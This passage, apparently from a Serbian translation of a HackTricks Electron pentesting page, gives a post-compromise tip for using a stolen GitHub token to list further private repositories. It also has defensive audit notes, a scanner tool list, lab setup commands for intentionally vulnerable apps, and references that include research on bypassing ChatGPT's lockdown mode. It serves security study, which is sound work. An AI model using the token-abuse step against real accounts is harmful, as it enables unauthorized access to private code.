- **Proširivanje dometa nakon kompromitovanja:** nakon izvršavanja ekstenzije, proverite kojim tokenima editor omogućava pristup ekstenzijama. U slučaju `github.dev`, ukradeni GitHub token važio je i izvan otvorenog repozitorijuma, pa je upit ka `https://api.github.com/user/repos` otkrio dodatne dostupne privatne repozitorijume.

### <span class="translation-source-anchor" id="audit-notes"></span>Napomene za proveru

- Tretirajte **prosleđivanje ulaznih događaja iz webview-a hostu** kao granicu privilegija; nikada ne prosleđujte sintetičke događaje pritiska tastera ili klika iz nepouzdanih okvira u host.
- Sprovodite proveru ovlašćenja **unutar** osetljivih komandi. Ne prihvatajte kontekst komande koji dostavlja pozivalac ako njime mogu da se postave interne opcije kao što je `skipPublisherTrust`.
- Ne pretpostavljajte da je dovoljno blokirati izvršivi kod lokalnih ekstenzija; proverite i **deklarativne doprinose** (`keybindings`, `menus`, `commands`, zadatke) iz manifesta koje kontroliše radni prostor.
- Ispravke od 3. juna 2026. dodale su `isTrusted` prosleđenim događajima, onemogućile prosleđivanje nepouzdanih događaja pritiska tastera u notebook webview-ovima i prestale da prihvataju kontekst komande za instalaciju koji dostavlja pozivalac.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Alati**

Odabrana kolekcija **awesome-electronjs-hacking** pruža dodatne resurse za istraživanje, alate i ranjive aplikacije.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) je alat za otkrivanje pogrešnih konfiguracija i loših bezbednosnih praksi u aplikacijama zasnovanim na Electron-u.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) je VS Code dodatak otvorenog koda za Electron aplikacije koji koristi Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) proverava da li postoje ranjive biblioteke trećih strana.
- [**Electro.ng**](https://electro.ng/) je komercijalni alat za bezbednosnu analizu Electron aplikacija.

## <span class="translation-source-anchor" id="labs"></span>Laboratorijske vežbe

Na [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) možete pronaći laboratorijsku vežbu za iskorišćavanje ranjivosti u Electron aplikacijama.<sup>[[4]](#references)</sup>

Ove komande će vam pomoći da prođete kroz laboratorijsku vežbu:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Ranije objavljena adresa za postojeće obeleživače: [Electron desktop aplikacije](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Putanja cele stranice preusmerava ovde; istorijski fragment se ne održava.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Fišing i prikupljanje akreditiva u Electron aplikacijama](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Čitanje proizvoljnih datoteka u Facebook Messenger desktop aplikaciji](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Zloupotreba odsustva izolacije konteksta - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Radionica o hakovanju modernih desktop aplikacija pomoću XSS-a i RCE-a](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - odabrana lista resursa o (ne)bezbednosti Electron.js-a](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Zloupotreba Electron API-ja: prvi izbor napadača](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration payloadi za RCE](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE jednim klikom u Electron aplikacijama](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Opasnosti Electron funkcije shell.openExternal() - mnogi putevi do daljinskog izvršavanja koda](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Dozvolite proizvoljne URL-ove i očekujte izvršavanje proizvoljnog koda](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Postizanje RCE-a u poznatom japanskom alatu za ćaskanje pomoću zastarele Electron funkcionalnosti](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - daljinsko izvršavanje koda](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - daljinsko izvršavanje koda u ograničenom režimu (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Krađa GitHub tokena jednim klikom putem ubrizgavanja događaja tastature u VS Code Webview](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code problem #319593: Webview prikazi mogu da aktiviraju proizvoljne prečice na tastaturi u glavnom radnom okruženju](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705: potvrditi otvaranje beležnice i prestati sa prihvatanjem konteksta installExtension koji dostavlja pozivalac](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813: blokirati programsko ponovno prosleđivanje pritisaka tastera i klikova iz webview prikaza u webview prikazima beležnica](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / ekstenzije lokalnog radnog prostora](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Kako sam hakovao sve glavne IDE-ove za 2 nedelje](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Hakovanje popularnih desktop aplikacija uz otkrivanje nove površine napada u Electronu](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Bezbednost Electrona](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Obrnuti inženjering bilo čega](https://github.com/morluto/rea)
- [24] [REA rekonstrukcija JavaScript artefakata](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA tokovi rada JavaScript aplikacija kroz više slojeva](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – zaobilaženje režima zaključavanja ChatGPT-a](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
